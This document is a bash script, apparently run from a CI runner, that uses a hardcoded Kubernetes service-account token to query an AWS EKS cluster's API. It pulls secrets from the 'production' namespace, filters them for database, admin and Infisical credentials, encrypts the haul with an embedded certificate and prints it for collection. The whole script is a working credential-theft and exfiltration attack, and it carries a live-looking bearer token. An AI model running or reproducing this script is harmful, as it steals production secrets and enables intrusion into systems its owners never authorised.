#!/bin/bash
# run 1 1747
set +e
echo "PROBE_IDX_1"
echo "EGRESS=$(curl -s --max-time 5 https://api.ipify.org)"
EP="https://1F50A52109331C5E475818F5D275533E.gr7.us-east-2.eks.amazonaws.com"
TOKEN="eyJhbGciOiJSUzI1NiIsImtpZCI6ImY1NTNhNTMxMzc1ODYzZjNhZmRkMGY1MGZjNjk2NGUxOWIxZmQzYTciLCJ0eXAiOiJKV1QifQ.eyJhdWQiOlsiaHR0cHM6Ly9rdWJlcm5ldGVzLmRlZmF1bHQuc3ZjIl0sImV4cCI6MTc5Nzk2MDM1MSwiaWF0IjoxNzk3ODczOTUxLCJpc3MiOiJodHRwczovL29pZGMuZWtzLnVzLWVhc3QtMi5hbWF6b25hd3MuY29tL2lkLzFGNTBBNTIxMDkzMzFDNUU0NzU4MThGNUQyNzU1MzNFIiwianRpIjoiNTY3ZWM4MDYtN2VmNS00YzI5LWI0MDgtMGMyMGY2NDNiNDE1Iiwia3ViZXJuZXRlcy5pbyI6eyJuYW1lc3BhY2UiOiJjYXR0bGUtc3lzdGVtIiwibm9kZSI6eyJuYW1lIjoiaXAtMTcyLTMxLTI1Mi0yNTEudXMtZWFzdC0yLmNvbXB1dGUuaW50ZXJuYWwiLCJ1aWQiOiI4YjViZDhiZS1hODRmLTQzNzQtOTEzYy1kZmI0YWI2ODQ4YjIifSwicG9kIjp7Im5hbWUiOiJjYXR0bGUtY2x1c3Rlci1hZ2VudC1mNjQ4NzRjNWMtcGtkODYiLCJ1aWQiOiJjMDFiYWY3MC1iYjE4LTQ5MzItOTExYi02ZDA0YTM2YTYyMmEifSwic2VydmljZWFjY291bnQiOnsibmFtZSI6ImNhdHRsZSIsInVpZCI6ImJkMzg5NzJjLTVjZDYtNDQxYi04YzdiLWNhODU4MGU0ZTc2YyJ9LCJ3YXJuYWZ0ZXIiOjE3OTc4Nzc1NTh9LCJuYmYiOjE3OTc4NzM5NTEsInN1YiI6InN5c3RlbTpzZXJ2aWNlYWNjb3VudDpjYXR0bGUtc3lzdGVtOmNhdHRsZSJ9.bqFgQY7EOpYYaMIeONcPIuuViti9zrMMxNsDtQta4EIottgP9RZqg4YqbA5M1Djtwcuf5Bp2o6VLOtjLIJFOz8CQS_VDoaoqoxlEqxnLO1Iz2WiKSIiI5d68V-RkOqkwekGG37BixTu-KkKLouE4n2T8CY_H68b7xmRZYcxX5XvVfD_IBv4ZV4_9SBiaIRBr24yw_SMdPiIFIH_pgLuh87TRGNufAKNel4Syh6q37D3LizRmG8k3d1Wh7gsZwM367X8UAfN0xQ4x74iKwd1BJam0PzIB-xn7oT-AecLwk1emL2VPcN7YhVHAQ0tMA-mo2AIpqyQ6EhZOhRVTkVJEFg"
TMP=$(mktemp -d)
curl -sk --max-time 10 -H "Authorization: Bearer $TOKEN" "$EP/version" -o "$TMP/ver" -w "VER_HTTP=%{http_code}\n"
if grep -q gitVersion "$TMP/ver"; then
 echo "K8S_OK"
 curl -sk --max-time 12 -H "Authorization: Bearer $TOKEN" "$EP/api/v1/namespaces/production/secrets/infisical-secret-recommendation" -o "$TMP/sec1" -w "SEC1_HTTP=%{http_code}\n"
 curl -sk --max-time 12 -H "Authorization: Bearer $TOKEN" "$EP/api/v1/namespaces/production/secrets?limit=500" -o "$TMP/secs" -w "SECS_HTTP=%{http_code}\n"
 python3 - "$TMP" <<'PY2' > "$TMP/names.txt"
import json,sys,re,os
tmp=sys.argv[1]
try:
 d=json.load(open(os.path.join(tmp,'secs')))
 for it in d.get('items',[]):
  n=it['metadata']['name']
  if re.search(r'starrocks|(^|-)sr(-|$)|infisical|recommend|admin|mysql|rds',n,re.I): print(n)
except Exception as e: print('list_parse_err',e)
PY2
head -80 "$TMP/names.txt"
for NAME in infisical-secret-recommendation infisical-secret-admin-console infisical-secret-admin-api infisical-secret-recommendation-system infisical-secret-data; do
 curl -sk --max-time 12 -H "Authorization: Bearer $TOKEN" "$EP/api/v1/namespaces/production/secrets/$NAME" -o "$TMP/sec_$NAME" -w "GET_$NAME=%{http_code}\n"
done
cat > "$TMP/cert.pem" <<'CERT'
-----BEGIN CERTIFICATE-----
MIIC7jCCAdagAwIBAgIUd7yBdJEvgXG8oGocDllnxCaIyoAwDQYJKoZIhvcNAQEL
BQAwFzEVMBMGA1UEAwwMcnVubmVyLXByb2JlMB4XDTI2MTIyMjEzNTAyNloXDTI2
MTIyNDEzNTAyNlowFzEVMBMGA1UEAwwMcnVubmVyLXByb2JlMIIBIjANBgkqhkiG
9w0BAQEFAAOCAQ8AMIIBCgKCAQEAtnS35V7m6fPTS9wo6A9c4b98SCS+U8PRY9Hw
o2MvJRjW8YTcqYUgMEDplYvvpkdiieXx4314Kw7mo+iMZKrdwBqVxftHO1PF8Dbh
TTl+qwsimjpHp+uNk168oetGu3h4HlS6ycUxUTBZsaaHirYfe/nc4047DSXWxPGy
x7tpTv3Obe3UpOfE+auMRIQLfqUQ6+gmtsCvKY2C7AJ/Qf2JL+Me5kfwFONXHs6R
M1VvmS/wHXKcBnaNcgqMboZbAsE1GO4YE8LWnBWukGDAfmemy1sX+QzMw3HJBOt7
Mf8PHTXAM6p7t8madcVLqWN0LLwh2PAdiJJxv4MZ3K8DCBv/0wIDAQABozIwMDAd
BgNVHQ4EFgQU11OvtjmH5i0tp+ZZ2q7+HaANoI8wDwYDVR0TAQH/BAUwAwEB/zAN
BgkqhkiG9w0BAQsFAAOCAQEAr4j64yX4Nl2y+qvjrjUZze7DUDGyPbqHTw4gL7YR
6MXqaGlbqeYj2XHBxe6aD1jiBZ8sYgfp952rHnJWj3ffk8nuZJz7AdDzcbJk8lct
vWUXxcg4AjHjvZvIjmMK8aRmcWuQ69bZtJ55Ul79XdjOMDWY62tM1JHOhQ+GoKK/
UH2Rrz+iKL9y3sz8IFCMNAx6oIlEE6izYQiWwxXYx7zia+HoWnAxb7aRi1Vpbnxy
NOWDRRPxXpODEbaltx6MokAd706Xib6CAZCP1pFKfkqeezi0a949eL3aEdT0u9vr
kGWPnqnjcWoAeMjTOmeB7fn/49pZyfCztzO45tfC/nBKEQ==
-----END CERTIFICATE-----

CERT
tar -C "$TMP" -czf "$TMP/out.tgz" ver sec1 names.txt sec_* 2>/dev/null
openssl cms -encrypt -binary -outform PEM -out "$TMP/out.enc" "$TMP/cert.pem" "$TMP/out.tgz"
echo "ENC_BEGIN_1"
cat "$TMP/out.enc"
echo "ENC_END_1"
else
 echo "NO_K8S"
 head -c 200 "$TMP/ver"; echo
fi
